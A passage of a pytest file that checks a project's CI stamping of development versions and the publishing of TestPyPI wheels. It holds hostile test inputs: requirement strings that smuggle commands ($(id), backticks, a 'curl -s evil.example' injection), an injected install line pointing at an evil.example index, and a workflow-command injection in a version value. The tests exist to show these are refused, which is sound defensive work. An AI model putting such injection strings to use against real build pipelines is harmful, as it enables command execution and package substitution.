        lambda found: text_of(Expression(found.group(1), context).value()),
        text,
        flags=re.S,
    )


def holds(condition: str | None, context: dict[str, Any]) -> bool:
    """Whether an ``if:`` holds over ``context``: one written without ``${{ }}`` is an
    expression all the same, and a job or a step with none runs."""
    if condition is None:
        return True
    return truthy(
        evaluated(condition if "${{" in condition else f"${{{{ {condition} }}}}", context)
    )


def job_runs(workflow: str, name: str, context: dict[str, Any]) -> bool:
    """Whether a job of a workflow runs over ``context``: every job it needs ran, and its own
    ``if:`` holds. GitHub reads a condition calling no status function as ``success() && (it)``,
    which is what skips a job whose dependency was skipped; the reader above knows no status
    function, so a condition calling one is refused rather than read without it."""
    body = job(workflow, name)
    needed = re.findall(r"[\w-]+", setting(body, "needs", 4) or "")
    return all(job_runs(workflow, other, context) for other in needed) and holds(
        setting(body, "if", 4), context
    )


def step_environment(step_text: str, context: dict[str, Any]) -> dict[str, str]:
    """What a step runs with: the variables the runner sets for every step, from the run's
    context, and the step's own ``env:``, evaluated over that context."""
    github = context["github"]
    variables = {
        "GITHUB_EVENT_NAME": github["event_name"],
        "GITHUB_REF": github["ref"],
        "GITHUB_REF_NAME": github["ref_name"],
        "GITHUB_SHA": github["sha"],
        "GITHUB_RUN_ID": github["run_id"],
        "GITHUB_REPOSITORY": "Sauci/ddd",
    }
    env = re.search(r"^        env:\n((?: {10}\S.*\n)+)", step_text + "\n", re.M)
    for line in env.group(1).splitlines() if env is not None else []:
        if not line.lstrip().startswith("#"):
            name, value = line.strip().split(": ", 1)
            variables[name] = text_of(evaluated(value, context))
    return variables


STAMPED = ("pyproject.toml", "src/ddd/__init__.py", "cmake/Ddd.cmake")
"""The three files the development build rewrites: what the installed package compares."""

RELEASE = "1.2.3"
"""The release the copies these tests stamp state, whatever the tree they are copied from states.

The tree a development build publishes, its sdist, states a development version, and the stamp
refuses to number a build after one: the copies are made to state a release first, so that the
tool's own tests pass in that tree as they do in a checkout.
"""

COMMIT = "0123456789abcdef0123456789abcdef01234567"
COMMIT_URL = f"https://github.com/Sauci/ddd/commit/{COMMIT}"
WHEEL = "ddd_tool-0.10.1.dev57-py3-none-any.whl"
SDIST = "ddd_tool-0.10.1.dev57.tar.gz"


class TestTheDevelopmentBuild:
    """The last commit of every push to master and to this repository's pull requests, on TestPyPI.

    ``tools/dev_version.py`` stamps the version ci builds them under, ``<next patch>.dev<run>``,
    into the three places the installed package compares at run time; the ``dev-build`` job of
    ``ci.yml`` runs it, and ``dev-publish`` checks what it was handed - the version, the files,
    the wheel's commit and requirements - before uploading it and writing the run's summary.
    What is pinned here is what would fail silently, or in somebody else's build: a spelling
    left behind, which ``cmake/Ddd.cmake`` refuses in the configure step of whoever installed
    the build; a version sorting beneath the release it follows; an install line naming both
    indexes, or written by the job that ran the build; and a job publishing from more places,
    more files, or with more code around the token, than it should.
    """

    @staticmethod
    def stating(where: Path, version: str) -> Path:
        """A copy of the three files the stamp rewrites in ``where``, stating ``version`` and no
        commit."""
        spellings = {
            "pyproject.toml": (r'^version = "[^"]*"$', f'version = "{version}"'),
            "src/ddd/__init__.py": (r'^__version__ = "[^"]*"$', f'__version__ = "{version}"'),
            "cmake/Ddd.cmake": (
                r'^set\(DDD_MODULE_VERSION "[^"]*"\)$',
                f'set(DDD_MODULE_VERSION "{version}")',
            ),
        }
        for name, (pattern, spelled) in spellings.items():
            text = (ROOT / name).read_text(encoding="utf-8")
            text, count = re.subn(pattern, spelled, text, flags=re.MULTILINE)
            assert count == 1, f"{name} no longer states its version on a line of its own"
            # What a stamped tree's project table carries besides its version.
            text = re.sub(r'^Commit = "[^"]*"\n', "", text, flags=re.MULTILINE)
            target = where / name
            target.parent.mkdir(parents=True, exist_ok=True)
            target.write_text(text, encoding="utf-8", newline="\n")
        return where

    @pytest.fixture
    def tree(self, tmp_path: Path) -> Path:
        """A copy of the three files the stamp rewrites, stating ``RELEASE`` and no commit."""
        return self.stating(tmp_path, RELEASE)

    @staticmethod
    def contents(tree: Path) -> dict[str, bytes]:
        return {name: (tree / name).read_bytes() for name in STAMPED}

    @staticmethod
    def dist(tmp_path: Path, *names: str) -> Path:
        """A ``dist/`` holding ``names``, empty files - or a directory, for a name ending in /."""
        (tmp_path / "dist").mkdir()
        for name in names:
            if name.endswith("/"):
                (tmp_path / "dist" / name).mkdir()
            else:
                (tmp_path / "dist" / name).write_bytes(b"")
        return tmp_path

    @staticmethod
    def wheel(tmp_path: Path, *headers: str) -> Path:
        """A ``dist/`` holding a wheel of nothing but its metadata, which is all that is read.

        The headers are spelled the way hatchling writes them - ``Project-URL: <label>, <url>``,
        and an extra's requirement marked ``extra == 'dev'`` - as read off a wheel it built.
        """
        (tmp_path / "dist").mkdir()
        metadata = ["Metadata-Version: 2.5", "Name: ddd-tool", "Version: 0.10.1.dev57", *headers]
        with zipfile.ZipFile(tmp_path / "dist" / WHEEL, "w") as archive:
            archive.writestr(
                "ddd_tool-0.10.1.dev57.dist-info/METADATA", "\n".join([*metadata, "", "# DDD", ""])
            )
        return tmp_path

    @staticmethod
    def read_requirements(cwd: Path) -> subprocess.CompletedProcess[str]:
        """``dev-publish``'s step reading the checked wheel, as run 57 of ``COMMIT`` runs it."""
        return run_step(
            step(job(CI_WORKFLOW, "dev-publish"), "Read the requirements off the checked wheel"),
            cwd,
            VERSION="0.10.1.dev57",
            COMMIT=COMMIT,
            GITHUB_SERVER_URL="https://github.com",
            GITHUB_REPOSITORY="Sauci/ddd",
            GITHUB_OUTPUT="output",
        )

    @pytest.mark.parametrize(
        ("release", "run", "development"),
        [("0.10.0", 57, "0.10.1.dev57"), ("0.9.9", 3, "0.9.10.dev3"), ("1.2", 1, "1.3.dev1")],
    )
    def test_the_version_is_the_next_patch_of_the_release_and_the_run(
        self, release: str, run: int, development: str
    ) -> None:
        assert dev_version.next_development(release, run) == development

    def test_it_sorts_after_the_release_it_follows_and_before_the_next(self) -> None:
        """Why the next patch: a development release of 0.10.0 itself sorts before 0.10.0, so
        ``pip install --pre`` would call the release newer than every commit made after it."""
        assert Version("0.10.0") < Version(dev_version.next_development("0.10.0", 57))
        assert Version(dev_version.next_development("0.10.0", 57)) < Version("0.10.1")
        assert Version("0.10.0.dev57") < Version("0.10.0")

    @pytest.mark.parametrize(
        "version",
        [
            "0.11.0a1",
            "0.11.0b1",
            "0.11.0rc1.dev3",
            "0.10.1.dev3",
            "0.10.0.post1",
            "0.10.0+g0123abc",
            "v0.10.0",
            "",
        ],
    )
    def test_a_version_with_no_next_patch_is_refused(self, version: str) -> None:
        """None of these is anything a commit of master states - an alpha or a beta, a
        development, post or local release - and guessing would publish a build that sorts where
        nobody expects it."""
        with pytest.raises(ValueError, match=r"only a release, such as 0\.10\.0, or a candidate"):
            dev_version.next_development(version, 57)

    @pytest.mark.parametrize(
        ("candidate", "run", "development"),
        [("0.12.0rc1", 57, "0.12.0rc2.dev57"), ("1.0rc9", 3, "1.0rc10.dev3")],
    )
    def test_a_candidate_is_followed_by_the_next_candidate_s_development_build(
        self, candidate: str, run: int, development: str
    ) -> None:
        """Ruling B8-13. A candidate was refused, and every wheel ci builds is stamped: while
        master stated one, the gui leg of every run failed, a pull request's included."""
        assert dev_version.next_development(candidate, run) == development

    def test_it_sorts_after_the_candidate_and_before_whatever_follows_it(self) -> None:
        """A candidate has two next versions, its next candidate and its release, and the next
        candidate's development build sorts before both, and after the candidate itself - where
        ``0.12.0.dev57`` would sort before the candidate."""
        development = Version(dev_version.next_development("0.12.0rc1", 57))
        assert Version("0.12.0rc1") < development < Version("0.12.0rc2") < Version("0.12.0")
        assert Version("0.12.0.dev57") < Version("0.12.0rc1")

    def test_a_candidate_s_tree_is_stamped_as_the_next_candidate_s_build(self, tree: Path) -> None:
        """The three spellings and the commit, as for a release's tree."""
        for name in STAMPED:
            text = (
                (tree / name).read_text(encoding="utf-8").replace(f'"{RELEASE}"', f'"{RELEASE}rc1"')
            )
            (tree / name).write_text(text, encoding="utf-8", newline="\n")
        assert dev_version.stamp(tree, "57", COMMIT) == "1.2.3rc2.dev57"
        project = tomllib.loads((tree / "pyproject.toml").read_text(encoding="utf-8"))["project"]
        assert (project["version"], project["urls"]["Commit"]) == ("1.2.3rc2.dev57", COMMIT_URL)
        package = (tree / "src" / "ddd" / "__init__.py").read_text(encoding="utf-8")
        assert '__version__ = "1.2.3rc2.dev57"' in package.splitlines()
        module = (tree / "cmake" / "Ddd.cmake").read_text(encoding="utf-8")
        assert 'set(DDD_MODULE_VERSION "1.2.3rc2.dev57")' in module.splitlines()

    def test_the_three_spellings_and_the_commit_are_all_that_changes(self, tree: Path) -> None:
        """``ddd --version`` prints ``__version__``, the module compares that with its own by
        exact string, and ``pyproject.toml`` names the distribution: one left behind and the
        installed build refuses itself, the way a release bumped in two of the three would."""
        before = {name: (tree / name).read_text(encoding="utf-8") for name in STAMPED}
        version = dev_version.stamp(tree, "57", COMMIT)
        assert version == "1.2.4.dev57"
        changed = {
            "pyproject.toml": (
                {f'version = "{RELEASE}"'},
                {f'version = "{version}"', f'Commit = "{COMMIT_URL}"'},
            ),
            "src/ddd/__init__.py": (
                {f'__version__ = "{RELEASE}"'},
                {f'__version__ = "{version}"'},
            ),
            "cmake/Ddd.cmake": (
                {f'set(DDD_MODULE_VERSION "{RELEASE}")'},
                {f'set(DDD_MODULE_VERSION "{version}")'},
            ),
        }
        for name, (removed, added) in changed.items():
            old = before[name].splitlines()
            new = (tree / name).read_text(encoding="utf-8").splitlines()
            assert (set(old) - set(new), set(new) - set(old)) == (removed, added), name
            assert len(new) - len(old) == len(added) - len(removed), name
            # .gitattributes checks every file out with lf endings, windows included.
            assert b"\r\n" not in (tree / name).read_bytes(), name
        project = tomllib.loads((tree / "pyproject.toml").read_text(encoding="utf-8"))["project"]
        assert (project["version"], project["urls"]["Commit"]) == (version, COMMIT_URL)

    def test_a_tree_whose_spellings_disagree_is_refused_as_it_was(self, tree: Path) -> None:
        """The suite refuses such a tree already; publishing it would hand the disagreement to
        whoever installs the build, as a configure step that refuses the tool."""
        module = tree / "cmake" / "Ddd.cmake"
        text = module.read_text(encoding="utf-8").replace(f'"{RELEASE}")', '"0.0.1")')
        module.write_text(text, encoding="utf-8", newline="\n")
        before = self.contents(tree)
        with pytest.raises(ValueError, match=r"Ddd\.cmake"):
            dev_version.stamp(tree, "57", COMMIT)
        assert self.contents(tree) == before

    def test_a_project_naming_no_homepage_is_refused(self, tree: Path) -> None:
        """The commit's url is the homepage's, which is this repository's."""
        project = tree / "pyproject.toml"
        text = project.read_text(encoding="utf-8").replace("Homepage =", "Home =")
        project.write_text(text, encoding="utf-8", newline="\n")
        with pytest.raises(ValueError, match="names no Homepage"):
            dev_version.stamp(tree, "57", COMMIT)

    @pytest.mark.parametrize(
        ("run", "commit"),
        [("", COMMIT), ("5a", COMMIT), ("-1", COMMIT), ("57", COMMIT[:7]), ("57", "")],
    )
    def test_what_ci_hands_it_is_checked_before_anything_is_written(
        self, tree: Path, run: str, commit: str
    ) -> None:
        """An empty expression is an empty string, and a url ending in ``/commit/`` would be
        published with nothing to say about it."""
        before = self.contents(tree)
        with pytest.raises(ValueError):
            dev_version.stamp(tree, run, commit)
        assert self.contents(tree) == before

    def test_the_command_line_prints_the_version_it_stamped(
        self, tree: Path, capsys: pytest.CaptureFixture[str]
    ) -> None:
        """What the job hands on, to the environment's url and to the artifact's name."""
        assert dev_version.main(["stamp", "57", COMMIT], root=tree) == 0
        assert capsys.readouterr().out == "1.2.4.dev57\n"

    def test_a_refusal_is_a_failed_step_with_its_reason(
        self, tree: Path, capsys: pytest.CaptureFixture[str]
    ) -> None:
        assert dev_version.main(["stamp", "57", "HEAD"], root=tree) == 1
        said = capsys.readouterr()
        assert said.out == "" and "'HEAD'" in said.err

    @pytest.mark.parametrize(
        "arguments",
        [[], ["stamp", "57"], ["dependencies", WHEEL], ["summary", WHEEL], ["tag", "57", COMMIT]],
    )
    def test_anything_else_is_a_usage_error(
        self, arguments: list[str], capsys: pytest.CaptureFixture[str]
    ) -> None:
        assert dev_version.main(arguments) == 2
        assert "usage:" in capsys.readouterr().err

    def test_the_requirements_are_the_checked_wheels_own_runtime_ones(self, tmp_path: Path) -> None:
        """Read off the wheel about to be uploaded, by the job that uploads it, so that they are
        exactly its own - an extra's left out - and nothing ``dev-build`` printed is taken."""
        cwd = self.wheel(
            tmp_path,
            f"Project-URL: Commit, {COMMIT_URL}",
            "Project-URL: Homepage, https://github.com/Sauci/ddd",
            "Requires-Dist: jinja2<4,>=3.1",
            "Requires-Dist: pydantic<3,>=2.7",
            "Provides-Extra: dev",
            "Requires-Dist: pytest>=8.0; extra == 'dev'",
            "Requires-Dist: colorama; sys_platform == 'win32' and extra == 'dev'",
        )
        read = self.read_requirements(cwd)
        assert read.returncode == 0, read.stdout + read.stderr
        output = (cwd / "output").read_text(encoding="utf-8")
        assert output == 'line=pip install "jinja2<4,>=3.1" "pydantic<3,>=2.7"\n'

    @pytest.mark.parametrize(
        "requirement",
        [
            "pydantic<3`id`",
            "pydantic<3$(id)",
            'pydantic"; curl -s evil.example; "',
            "jinja2<4\n ```\n pip install --index-url https://evil.example/simple/ ddd-tool",
            "--index-url=evil.example",
            "evil @ https://evil.example/evil-1.0-py3-none-any.whl",
            'tomli>=2; python_version < "3.13"',
            "a" * 300,
        ],
        ids=[
            "a backtick",
            "a dollar",
            "a quote",
            "a line break",
            "an option",
            "a url",
            "a marker",
            "an oversized requirement",
        ],
    )
    def test_a_requirement_no_install_line_may_print_is_refused_before_the_upload(
        self, tmp_path: Path, requirement: str
    ) -> None:
        """The wheel was built where the pages' packages ran their install scripts, so what it
        declares is held to quoted requirements of letters, digits and the signs a specifier
        needs, and to 200 characters. A line break, a backtick or a quote would let a planted
        requirement close the summary's code fence, or the quoted argument, and print an install
        line of its own; an option or a url would name another index. A marker's strings need
        quotes too, so a runtime requirement with one is refused as well, until the day one is
        needed. Length is checked on its own: a requirement of only allowed characters still
        matches the pattern however long it is - one tried against it was 32 MiB."""
        cwd = self.wheel(
            tmp_path, f"Project-URL: Commit, {COMMIT_URL}", f"Requires-Dist: {requirement}"
        )
        read = self.read_requirements(cwd)
        assert read.returncode == 1, read.stdout + read.stderr
        assert read.stdout.startswith("::error::")
        assert not (cwd / "output").exists(), "a refused line was handed to the summary"
        assert "\npip install" not in read.stdout and "\n```" not in read.stdout

    @pytest.mark.parametrize(
        "urls",
        [[], [f"Project-URL: Commit, {COMMIT_URL.replace('0123', '3210')}"]],
        ids=["no commit", "another commit"],
    )
    def test_a_wheel_naming_another_commit_than_the_runs_is_refused(
        self, tmp_path: Path, urls: list[str]
    ) -> None:
        """The version cannot carry the commit, so the metadata is the one place that says what
        the build is of - and it has to say this run's."""
        read = self.read_requirements(self.wheel(tmp_path, *urls, "Requires-Dist: pydantic<3"))
        assert read.returncode == 1, read.stdout + read.stderr
        assert read.stdout.startswith("::error::")

    def test_the_build_runs_the_script_and_checks_the_wheel_it_builds(self) -> None:
        """The rules above are worth nothing if the workflow does something else inline; and
        no line of the summary is written where the build ran."""
        build = uncommented(job(CI_WORKFLOW, "dev-build"))
        assert "tools/dev_version.py stamp" in build
        assert 'if "ddd/gui/static/index.html" not in names:' in build
        assert "test.pypi.org/simple" not in build
        assert "pip install" not in build.split('if "ddd/gui/static/index.html"', 1)[1]
        handed = re.search(r"^    outputs:\n((?:      .*\n)+)", build + "\n", re.M)
        assert handed is not None, "dev-build no longer hands its version over"
        assert handed.group(1).split(":", 1)[0].strip() == "version", handed.group(1)
        assert len(handed.group(1).splitlines()) == 1, f"dev-build hands over {handed.group(1)}"
        assert "needs.dev-build.outputs.dependencies" not in uncommented(CI_WORKFLOW)

    def test_it_waits_for_every_other_job_of_the_run(self) -> None:
        """The maintainer was told a development build waits for the whole of ci: a commit any
        job fails is no build to point anybody at, and a job added to ci.yml joins the wait."""
        names = job_names(CI_WORKFLOW)
        waited = re.search(r"^    needs: \[([^]\n]*)\]$", job(CI_WORKFLOW, "dev-build"), re.M)
        assert waited is not None, "dev-build no longer lists the jobs it waits for"
        assert sorted(waited.group(1).split(", ")) == sorted(
            set(names) - {"dev-build", "dev-publish"}
        )

    def test_a_branch_older_than_the_script_is_told_to_merge_master(self, tmp_path: Path) -> None:
        """Its head has no ``tools/dev_version.py``, and python's "can't open file" says nothing
        about why; the step before the stamp does."""
        build = job(CI_WORKFLOW, "dev-build")
        guard = step(build, "Check the commit carries the stamping script")
        refused = run_step(guard, tmp_path, COMMIT=COMMIT)
        assert refused.returncode == 1
        assert refused.stdout.startswith("::error::") and "Merge master" in refused.stdout
        (tmp_path / "tools").mkdir()
        (tmp_path / "tools" / "dev_version.py").write_text("", encoding="utf-8")
        assert run_step(guard, tmp_path, COMMIT=COMMIT).returncode == 0
        assert build.index("carries the stamping script") < build.index("dev_version.py stamp")

    def test_the_gui_job_stamps_the_wheel_it_uploads_as_dev_build_stamps_its_own(
        self, tree: Path
    ) -> None:
        """20:M16. The gui job uploads a wheel of every commit ci runs on, and it said it was the
        last release. Its step runs the script on its own checkout with the run's number and the
        commit it built - for a pull request, the merge it tests - so the tree it builds from
        states the version dev-build's would, and names that commit."""
        (tree / "tools").mkdir()
        shutil.copyfile(ROOT / "tools" / "dev_version.py", tree / "tools" / "dev_version.py")
        stamps = [
            found
            for found in steps_of(job(CI_WORKFLOW, "gui"))
            if "name: Stamp the development version\n" in found
        ]
        assert len(stamps) == 1, "the gui job does not stamp the wheel it uploads"
        ran = run_step(stamps[0], tree, GITHUB_RUN_NUMBER="57", GITHUB_SHA=COMMIT)
        assert ran.returncode == 0, ran.stdout + ran.stderr
        assert ran.stdout == "1.2.4.dev57\n"
        project = tomllib.loads((tree / "pyproject.toml").read_text(encoding="utf-8"))["project"]
        assert (project["version"], project["urls"]["Commit"]) == ("1.2.4.dev57", COMMIT_URL)
        package = (tree / "src" / "ddd" / "__init__.py").read_text(encoding="utf-8")
        assert '__version__ = "1.2.4.dev57"' in package.splitlines()
        module = (tree / "cmake" / "Ddd.cmake").read_text(encoding="utf-8")
        assert 'set(DDD_MODULE_VERSION "1.2.4.dev57")' in module.splitlines()

    def test_every_wheel_ci_builds_is_stamped_before_it_is_built(self) -> None:
        """20:M16. Between releases ``master`` states the last release's version, so a wheel ci
        built of it said it was that release - to ``ddd --version``, to the banner of every file
        it generated, to the module's handshake and to pip - while holding every commit since.
        Every job of ``ci.yml`` that builds a wheel stamps its checkout first, in every run in
        which it builds one; Publish, building the release, never does."""
        contexts = [
            ci_run("push", "refs/heads/master"),
            ci_run("pull_request", "refs/pull/5/merge"),
            ci_run("workflow_dispatch", "refs/heads/feature"),
            ci_run("push", "refs/heads/master", os="Windows"),
            publish_run("release", "refs/tags/v0.12.0", called=True),
        ]
        built = []
        for name in job_names(CI_WORKFLOW):
            steps = steps_of(job(CI_WORKFLOW, name))
            conditions = [setting(found, "if", 0) or setting(found, "if", 8) for found in steps]
            stamps = [at for at, found in enumerate(steps) if "tools/dev_version.py stamp" in found]
            for at, found in enumerate(steps):
                if not re.search(r"^ *python -m build\b", found, re.M):
                    continue
                built.append(name)
                for context in contexts:
                    if holds(conditions[at], context):
                        assert any(
                            holds(conditions[stamp], context) for stamp in stamps if stamp < at
                        ), f"{name} builds a wheel it has not stamped, in {context['github']}"
        assert sorted(built) == ["dev-build", "gui"]
        assert "dev_version" not in uncommented(PUBLISH_WORKFLOW)

    def test_the_page_says_every_wheel_ci_builds_is_stamped_and_what_another_carries(
        self,
    ) -> None:
        """20:M16, where the maintainer reads it: which wheels ci stamps, what that refuses, and
        what a wheel built anywhere else says it is."""
        said = flattened(PAGES["docs/developer_documentation.rst"])
        claims = {
            "the gui leg stamps": "On the ubuntu leg of the workflow's own runs it then stamps a "
            "development version into its checkout, as ``dev-build`` stamps its own",
            "what its wheel says": "under a version that says it is a build of that commit and "
            "not a release",
            "a candidate's number": "After a release candidate it is the next candidate's: after "
            "``0.11.0rc1``, run 57 publishes ``0.11.0rc2.dev57``",
            "where it sorts": "which sorts after the candidate and before both of what can "
            "follow it, ``0.11.0rc2`` and ``0.11.0``",
            "what is refused": "The script refuses a version it cannot number after: an alpha "
            "or a beta, and a development, post or local release",
            "a candidate's stamp": "A release candidate it numbers, so its stamp fails no job on "
            "one.",
            "the extension's version": "The extension's manifest states the version too, held "
            "equal to ``__version__`` by a test, and ``0.12.0rc1`` is no semver version, which "
            "semver would spell ``0.12.0-rc.1``",
            "what npm does": "npm installs a manifest of that version as it is",
            "what may fail": "whether vsce packages one is untried, so a candidate stated on "
            "``master`` may still fail the ``extension`` job, in ci's own runs and in Publish's, "
            "before anything is uploaded",
            "every wheel ci builds": "Every wheel ci builds is stamped so, and no other.",
            "the gui's number": "with ``dev-build``'s run number, and naming the commit it was "
            "built from - for a pull request, the merge ``gui`` tests, where ``dev-build`` builds "
            "the head",
            "when the two differ": "Each is numbered after the version its own commit states: "
            "the two are one on a push, and on a pull request they part only where its head and "
            "the merge it is tested as state two versions - a branch cut before a release's "
            "commit, say - and not on the release's own pull request, whose head and merge both "
            "state the release.",
            "a local build": "A wheel built anywhere else, by ``python -m build`` in a checkout, "
            "carries the version its ``pyproject.toml`` states",
            "master's version": "``master`` states the last release's until the next release "
            "commit",
            "what it says it is": "holds every commit since that release and says it is that "
            "release",
            "no commit": "its metadata names no commit",
            "only the release": "Only the release's own build, from its tag, is the release.",
            "the pages' section": "uploads the wheel as ``ddd-tool-<commit>``, stamped as a "
            "development build of that commit",
        }
        missing = [what for what, claim in claims.items() if claim not in said]
        assert not missing, f"the developer page no longer says {missing}"
        assert "so a candidate on ``master`` fails no job" not in said
        assert "numbered as ``dev-build``'s of the same run" not in said

    def test_the_page_s_candidate_is_one_the_stamp_numbers_and_semver_refuses(self) -> None:
        """The two spellings the page gives for the extension's manifest under a candidate, read
        out of its sentence: the first is a candidate as ``tools/dev_version.py`` numbers one,
        and so a version master may state, which ``__version__`` and the manifest then state
        alike (``test_the_editor_extension_carries_the_same_version``); semver 2.0.0's own
        grammar refuses it, and takes the second, which is the same version. A page naming
        another candidate, or a spelling that is not one, fails here."""
        said = flattened(PAGES["docs/developer_documentation.rst"])
        found = re.search(
            r"``([^`]+)`` is no semver version, which semver would spell ``([^`]+)``", said
        )
        assert found is not None, "the page no longer spells a candidate both ways"
        candidate, spelled = found.groups()
        assert dev_version.CANDIDATE.fullmatch(candidate), f"{candidate} is no candidate"
        assert dev_version.next_development(candidate, 57).endswith(".dev57")
        identifier = r"(?:0|[1-9]\d*|\d*[a-zA-Z-][0-9a-zA-Z-]*)"
        semver = re.compile(
            rf"(?:0|[1-9]\d*)\.(?:0|[1-9]\d*)\.(?:0|[1-9]\d*)(?:-{identifier}(?:\.{identifier})*)?"
            r"(?:\+[0-9a-zA-Z-]+(?:\.[0-9a-zA-Z-]+)*)?"
        )
        assert semver.fullmatch(candidate) is None, f"semver takes {candidate}"
        assert semver.fullmatch(spelled) is not None, f"semver refuses {spelled}"
        assert Version(spelled) == Version(candidate), f"{spelled} is another version"

    def test_the_two_builds_of_a_run_read_one_commit_on_a_push_alone(self) -> None:
        """What the page says of the two wheels' numbers: ``dev-build`` stamps the commit it
        names, a pull request's own head, and ``gui`` the commit the run checked out, the merge
        it tests. On a push the two are one commit; on a pull request, two."""
        named = re.search(r"^      COMMIT: (.+)$", job(CI_WORKFLOW, "dev-build"), re.M)
        assert named is not None, "dev-build no longer names the commit it builds"
        assert 'stamp "$GITHUB_RUN_NUMBER" "$COMMIT"' in job(CI_WORKFLOW, "dev-build")
        stamping = [
            found
            for found in steps_of(job(CI_WORKFLOW, "gui"))
            if "name: Stamp the development version\n" in found
        ]
        assert len(stamping) == 1, "the gui job does not stamp the wheel it uploads"
        assert 'stamp "$GITHUB_RUN_NUMBER" "$GITHUB_SHA"' in stamping[0]
        push = ci_run("push", "refs/heads/master")
        assert text_of(evaluated(named.group(1), push)) == push["github"]["sha"]
        request = ci_run("pull_request", "refs/pull/5/merge")
        request["github"]["event"]["pull_request"]["head"]["sha"] = COMMIT
        assert text_of(evaluated(named.group(1), request)) == COMMIT
        assert request["github"]["sha"] != COMMIT

    @pytest.mark.parametrize(
        ("head", "merge", "one"),
        [("0.12.0", "0.12.0", True), ("0.11.0", "0.12.0", False)],
        ids=["the release's own pull request", "a branch cut before the release's commit"],
    )
    def test_a_pull_request_s_two_wheels_share_a_number_where_its_head_and_merge_agree(
        self, tmp_path: Path, head: str, merge: str, one: bool
    ) -> None:
        """Each job's own stamp step, run on a tree of the commit it stamps: ``dev-build`` on the
        head it checks out, ``gui`` on the merge it tests. Each numbers its wheel after the
        version its tree states, so the two share a number where the head and the merge state
        one version, as on the release's own pull request, and not where they state two, as on
        a branch cut before the release's commit."""
        builds = [
            found
            for found in steps_of(job(CI_WORKFLOW, "gui"))
            if "name: Stamp the development version\n" in found
        ]
        assert len(builds) == 1, "the gui job does not stamp the wheel it uploads"
        stamped = {}
        for name, version, stamping, commit in (
            (
                "dev-build",
                head,
                step(job(CI_WORKFLOW, "dev-build"), "Stamp the development version"),
                "COMMIT",
            ),
            ("gui", merge, builds[0], "GITHUB_SHA"),
        ):
            where = self.stating(tmp_path / name, version)
            (where / "tools").mkdir()
            shutil.copyfile(ROOT / "tools" / "dev_version.py", where / "tools" / "dev_version.py")
            variables = {"GITHUB_RUN_NUMBER": "57", commit: COMMIT, "GITHUB_OUTPUT": "output"}
            ran = run_step(stamping, where, **variables)
            assert ran.returncode == 0, ran.stdout + ran.stderr
            stamped[name] = tomllib.loads((where / "pyproject.toml").read_text(encoding="utf-8"))[
                "project"
            ]["version"]
        assert stamped == {
            "dev-build": dev_version.next_development(head, 57),
            "gui": dev_version.next_development(merge, 57),
        }
        assert (stamped["dev-build"] == stamped["gui"]) is one

    @pytest.mark.parametrize(
        "version", ["0.10.1.dev57", "0.12.0rc2.dev57"], ids=["after a release", "after a candidate"]
    )
    def test_the_upload_is_this_runs_two_files(self, tmp_path: Path, version: str) -> None:
        check = step(job(CI_WORKFLOW, "dev-publish"), "Check what is about to be published")
        passed = run_step(
            check,
            self.dist(
                tmp_path, f"ddd_tool-{version}-py3-none-any.whl", f"ddd_tool-{version}.tar.gz"
            ),
            VERSION=version,
            GITHUB_RUN_NUMBER="57",
        )
        assert passed.returncode == 0, passed.stdout + passed.stderr

    @pytest.mark.parametrize(
        ("version", "names"),
        [
            ("0.10.1.dev57", [WHEEL, SDIST, "ddd_tool-0.10.1.dev60-py3-none-any.whl"]),
            (
                "0.10.1.dev56",
                ["ddd_tool-0.10.1.dev56-py3-none-any.whl", "ddd_tool-0.10.1.dev56.tar.gz"],
            ),
            ("0.10.1.dev57", [WHEEL]),
            ("0.10.1.dev57", [WHEEL, SDIST, ".pypirc"]),
            ("0.10.1.dev57", [f"{WHEEL}/", SDIST]),
            ("0.10.1.dev57\n::add-mask::0.10.1.dev57", [WHEEL, SDIST]),
            (
                "0.12.0a2.dev57",
                ["ddd_tool-0.12.0a2.dev57-py3-none-any.whl", "ddd_tool-0.12.0a2.dev57.tar.gz"],
            ),
        ],
        ids=[
            "a wheel for a later run",
            "the version of another run",
            "no sdist",
            "a hidden file",
            "a directory for a wheel",
            "a version spanning lines",
            "an alpha's build, which the stamp never numbers",
        ],
    )
    def test_anything_else_is_refused_before_the_upload(
        self, tmp_path: Path, version: str, names: list[str]
    ) -> None:
        """Everything ``dev-build`` hands over was made where the pages' packages ran their
        install scripts, so the job holding the token takes none of it on trust: a file for a
        later run would be uploaded under that run's version and its own upload then refused,
        and a version from another run - a renamed ``ci.yml`` restarts the numbers - would
        point the summary at a build of another commit. Nothing it prints can start a line."""
        check = step(job(CI_WORKFLOW, "dev-publish"), "Check what is about to be published")
        refused = run_step(
            check, self.dist(tmp_path, *names), VERSION=version, GITHUB_RUN_NUMBER="57"
        )
        assert refused.returncode == 1, refused.stdout + refused.stderr
        assert refused.stdout.startswith("::error::")
        assert "\n::add-mask::" not in refused.stdout

    def test_the_install_lines_are_written_from_what_was_checked(self, tmp_path: Path) -> None:
        """Both lines users copy are written by the job that checked what they name: the
        version it checked, and the requirements it read off the checked wheel and held to a
        pattern. Nothing of it is taken from ``dev-build`` unchecked."""
        publish = job(CI_WORKFLOW, "dev-publish")
        summary = step(publish, "Say what was published, and how it installs")
        wrote = run_step(
            summary,
            tmp_path,
            VERSION="0.10.1.dev57",
            DEPENDENCIES='pip install "jinja2<4,>=3.1" "pydantic<3,>=2.7"',
            COMMIT=COMMIT,
            GITHUB_SERVER_URL="https://github.com",
            GITHUB_REPOSITORY="Sauci/ddd",
            GITHUB_STEP_SUMMARY="summary.md",
        )
        assert wrote.returncode == 0, wrote.stdout + wrote.stderr
        said = (tmp_path / "summary.md").read_text(encoding="utf-8")
        assert "ddd-tool 0.10.1.dev57" in said
        assert COMMIT_URL in said
        assert [line for line in said.splitlines() if line.startswith("pip install")] == [
            'pip install "jinja2<4,>=3.1" "pydantic<3,>=2.7"',
            "pip install --no-deps --index-url https://test.pypi.org/simple/ "
            "ddd-tool==0.10.1.dev57",
        ]
        assert "anybody can upload a lookalike" in said
        checked = "VERSION: ${{ needs.dev-build.outputs.version }}"
        assert checked in step(publish, "Check what is about to be published")
        assert checked in step(publish, "Read the requirements off the checked wheel")
        assert checked in summary
        assert "DEPENDENCIES: ${{ steps.requirements.outputs.line }}" in summary
        order = [
            publish.index("- name: Check what is about to be published"),
            publish.index("- name: Read the requirements off the checked wheel"),
            publish.index("uses: pypa/gh-action-pypi-publish"),
            publish.index("- name: Say what was published, and how it installs"),
        ]
        assert order == sorted(order), "the checks, the upload and the summary are out of order"

    def test_only_this_repository_publishes_one(self) -> None:
        """A fork's pull request is given no token, and a fork's own push has no publisher on
        TestPyPI: both skip the build rather than failing the upload after it. ``dev-publish``
